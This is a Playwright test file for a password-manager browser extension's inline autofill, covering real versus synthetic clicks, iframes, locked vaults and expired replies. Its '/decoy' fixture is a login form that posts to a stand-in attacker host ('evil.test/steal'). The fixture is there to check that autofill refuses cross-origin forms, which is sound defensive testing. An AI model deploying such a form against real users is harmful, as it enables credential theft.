// Browser tests for FILL-02 inline suggestions. Uses a disposable native host, not the desktop app.
import { chromium } from "playwright"
import assert from "node:assert/strict"
import { after, before, test } from "node:test"
import { createHash, generateKeyPairSync } from "node:crypto"
import { chmodSync, cpSync, mkdirSync, mkdtempSync, readFileSync, rmSync, writeFileSync } from "node:fs"
import http from "node:http"
import os from "node:os"
import path from "node:path"
import { fileURLToPath } from "node:url"

const repository = path.resolve(path.dirname(fileURLToPath(import.meta.url)), "../../../../..")
const source = path.join(repository, "apps/browser-extension")
const temporary = mkdtempSync(path.join(os.tmpdir(), "heisenberg-inline-"))
const statePath = path.join(temporary, "state.json")
const logPath = path.join(temporary, "host.log")
const demo = readFileSync(path.join(source, "demo/index.html"))
let browser, site, other, siteOrigin, otherOrigin, extensionId

const pages = {
  "/": demo,
  "/hidden": `<form method="post"><input name="u" autocomplete="username"><input type="password" name="p" style="display:none"></form><input id="plain">`,
  "/decoy": `<form method="post" action="http://evil.test/steal"><input name="u" autocomplete="username"><input type="password" name="p"></form>`,
  "/frame": `<iframe id="f" src="/"></iframe>`,
  "/script-focus": `<form method="post"><input id="u" autocomplete="username"><input id="p" type="password"></form>
    <script>document.getElementById("u").focus(); document.getElementById("u").click(); document.getElementById("u").dispatchEvent(new MouseEvent("click", {bubbles: true}))</script>`,
}

const serve = () => new Promise((resolve, reject) => {
  const server = http.createServer((request, response) => {
    response.writeHead(200, { "Content-Type": "text/html" })
    response.end(pages[request.url] ?? demo)
  })
  server.once("error", reject)
  server.listen(0, "127.0.0.1", () => resolve(server))
})
const setState = state => writeFileSync(statePath, JSON.stringify(state))
const log = () => readFileSync(logPath, "utf8").split("\n").filter(Boolean).map(line => JSON.parse(line))
const login = { record_id: "r1", title: "Demo account", username: "demo-user", password: "synthetic-pass-1" }

// The suggestion box lives in a closed shadow root, so read it through the DevTools protocol.
async function suggestion(page) {
  const cdp = await page.context().newCDPSession(page)
  try {
    const { root } = await cdp.send("DOM.getDocument", { depth: -1, pierce: true })
    const find = node => node.localName === "heisenberg-autofill" ? node : (node.children ?? []).map(find).find(Boolean)
    const host = find(root)
    if (!host) return null
    const text = node => (node.nodeType === 3 ? node.nodeValue : "") +
      [...(node.shadowRoots ?? []), ...(node.children ?? [])].map(text).join(" ")
    return text(host).replace(/\s+/g, " ").trim()
  } finally {
    await cdp.detach()
  }
}
const waitForSuggestion = async (page, expected) => {
  for (let attempt = 0; attempt < 40; attempt++) {
    const value = await suggestion(page)
    if (expected === null ? value === null : value?.includes(expected)) return value
    await page.waitForTimeout(100)
  }
  assert.fail(`suggestion never matched ${expected}; got ${await suggestion(page)}`)
}
const open = async (origin, route = "/") => {
  const page = await browser.newPage()
  await page.goto(origin + route.slice(1))
  return page
}

before(async () => {
  const profile = path.join(temporary, "profile")
  const extension = path.join(temporary, "extension")
  cpSync(path.join(source, "chromium"), extension, { recursive: true })
  const { publicKey } = generateKeyPairSync("rsa", { modulusLength: 2048 })
  const key = publicKey.export({ type: "spki", format: "der" })
  const id = createHash("sha256").update(key).digest("hex").slice(0, 32)
    .replace(/[0-9a-f]/g, digit => String.fromCharCode(97 + parseInt(digit, 16)))
  extensionId = id
  const manifestPath = path.join(extension, "manifest.json")
  writeFileSync(manifestPath, JSON.stringify({ ...JSON.parse(readFileSync(manifestPath, "utf8")), key: key.toString("base64") }))
  const host = path.join(temporary, "fake_host.py")
  cpSync(path.join(source, "tests/fake_host.py"), host)
  chmodSync(host, 0o700)
  const hosts = path.join(profile, "NativeMessagingHosts")
  mkdirSync(hosts, { recursive: true })
  writeFileSync(path.join(hosts, "com.heisenberg.vault.json"), JSON.stringify({
    name: "com.heisenberg.vault", description: "Disposable inline test host", path: host,
    type: "stdio", allowed_origins: [`chrome-extension://${id}/`],
  }))
  site = await serve()
  other = await serve()
  siteOrigin = `http://127.0.0.1:${site.address().port}/`
  otherOrigin = `http://127.0.0.1:${other.address().port}/`
  writeFileSync(logPath, "")

  setState({ locked: false, logins: { [siteOrigin.slice(0, -1)]: [login] } })
  browser = await chromium.launchPersistentContext(profile, {
    headless: true,
    ...(process.env.HEISENBERG_TEST_CHROMIUM ? { executablePath: process.env.HEISENBERG_TEST_CHROMIUM } : { channel: "chromium" }),
    env: { ...process.env, HEISENBERG_FAKE_HOST_STATE: statePath, HEISENBERG_FAKE_HOST_LOG: logPath },
    args: [`--disable-extensions-except=${extension}`, `--load-extension=${extension}`],
  })
})

after(async () => {
  await browser?.close()
  site?.close()
  other?.close()
  rmSync(temporary, { recursive: true, force: true })
})

test("click shows a suggestion, keyboard selection fills both fields", async () => {
  const page = await open(siteOrigin)
  await page.getByLabel("Username").click()
  await waitForSuggestion(page, "Demo account")
  assert.ok(!(await suggestion(page)).includes("synthetic-pass-1"))
  assert.deepEqual(log().map(item => item.action).filter(action => action === "fill"), [])
  await page.keyboard.press("ArrowDown")
  await page.keyboard.press("Enter")
  await page.waitForFunction(() => document.querySelector("[type=password]").value !== "")
  assert.equal(await page.getByLabel("Username").inputValue(), "demo-user")
  assert.equal(await page.getByLabel("Password").inputValue(), "synthetic-pass-1")
  await waitForSuggestion(page, null)
  await page.close()
})

test("a real mouse click on the suggestion fills the form", async () => {
  const page = await open(siteOrigin)
  const field = page.getByLabel("Password")
  await field.click()
  await waitForSuggestion(page, "Demo account")
  const list = await page.evaluate(() => {
    const { x, y, width, height } = document.querySelector("heisenberg-autofill").getBoundingClientRect()
    return { x, y, width, height }
  })
  const input = await field.boundingBox()
  assert.ok(Math.abs(list.x - input.x) < 2, "the list sits under the clicked field")
  // The first entry is the last row of the list.
  await page.mouse.click(list.x + list.width / 2, list.y + list.height - 18)
  await page.waitForFunction(() => document.querySelector("[type=password]").value !== "")
  assert.equal(await page.getByLabel("Username").inputValue(), "demo-user")
  await page.close()
})

test("a synthetic click on the suggestion never fills", async () => {
  const page = await open(siteOrigin)
  await page.getByLabel("Username").click()
  await waitForSuggestion(page, "Demo account")
  const fills = () => log().filter(item => item.action === "fill").length
  const before = fills()
  await page.evaluate(() => document.querySelector("heisenberg-autofill").click())
  await page.waitForTimeout(300)
  assert.equal(await page.getByLabel("Password").inputValue(), "")
  assert.equal(fills(), before)
  await page.close()
})

test("a site without a saved login shows nothing", async () => {
  const page = await open(otherOrigin)
  await page.getByLabel("Username").click()
  await page.waitForTimeout(500)
  assert.equal(await suggestion(page), null)
  assert.equal(await page.getByLabel("Password").inputValue(), "")
  await page.close()
})

test("page load, script focus and synthetic clicks never ask the desktop", async () => {
  const before = log().length
  const page = await open(siteOrigin, "/script-focus")
  await page.waitForTimeout(600)
  await page.evaluate(() => document.getElementById("p").focus())
  await page.waitForTimeout(300)
  assert.equal(await suggestion(page), null)
  assert.equal(log().length, before)
  await page.close()
})

test("hidden password field and cross-origin form action are ignored", async () => {
  for (const route of ["/hidden", "/decoy"]) {
    const page = await open(siteOrigin, route)
    await page.locator("input[name=u], #plain").first().click({ force: true })
    await page.waitForTimeout(400)
    assert.equal(await suggestion(page), null, route)
    await page.close()
  }
})

test("an iframe never gets a suggestion", async () => {
  const before = log().length
  const page = await open(siteOrigin, "/frame")
  await page.frameLocator("#f").getByLabel("Username").click()
  await page.waitForTimeout(500)
  assert.equal(await suggestion(page), null)
  assert.equal(log().length, before)
  await page.close()
})

test("a locked vault shows a locked notice and fills nothing", async () => {
  setState({ locked: true, logins: { [siteOrigin.slice(0, -1)]: [login] } })
  const page = await open(siteOrigin)
  await page.getByLabel("Username").click()
  const text = await waitForSuggestion(page, "locked")
  assert.ok(!text.includes("Demo account"))
  assert.equal(await page.getByLabel("Password").inputValue(), "")
  await page.close()
  setState({ locked: false, logins: { [siteOrigin.slice(0, -1)]: [login] } })
})

test("an expired credential reply is not applied", async () => {
  setState({ locked: false, now_ms: 1, logins: { [siteOrigin.slice(0, -1)]: [login] } })
  const page = await open(siteOrigin)
  await page.getByLabel("Username").click()
  await waitForSuggestion(page, "Demo account")
  await page.keyboard.press("ArrowDown")
  await page.keyboard.press("Enter")
  await page.waitForTimeout(500)
  assert.equal(await page.getByLabel("Password").inputValue(), "")
  assert.equal(await page.getByLabel("Username").inputValue(), "")
  await page.close()
  setState({ locked: false, logins: { [siteOrigin.slice(0, -1)]: [login] } })
})

test("the toolbar popup flow still lists and fills", async () => {
  const page = await open(siteOrigin)
  const runner = await browser.newPage()
  await runner.goto(`chrome-extension://${extensionId}/popup.html`)
  await page.bringToFront()
  const selection = await runner.evaluate(async () => {
    const { browserAutofill } = await import("./popup.js")
    return browserAutofill(chrome).list()
  })
  assert.equal(selection.ok, true, selection.code)
  const result = await runner.evaluate(async ({ selection, record }) => {
    const { browserAutofill } = await import("./popup.js")
    return browserAutofill(chrome).fill(selection, record)
  }, { selection, record: selection.entries[0].record_id })
  assert.equal(result.ok, true, result.code)
  assert.equal(await page.getByLabel("Password").inputValue(), "synthetic-pass-1")
  await runner.close()
  await page.close()
})
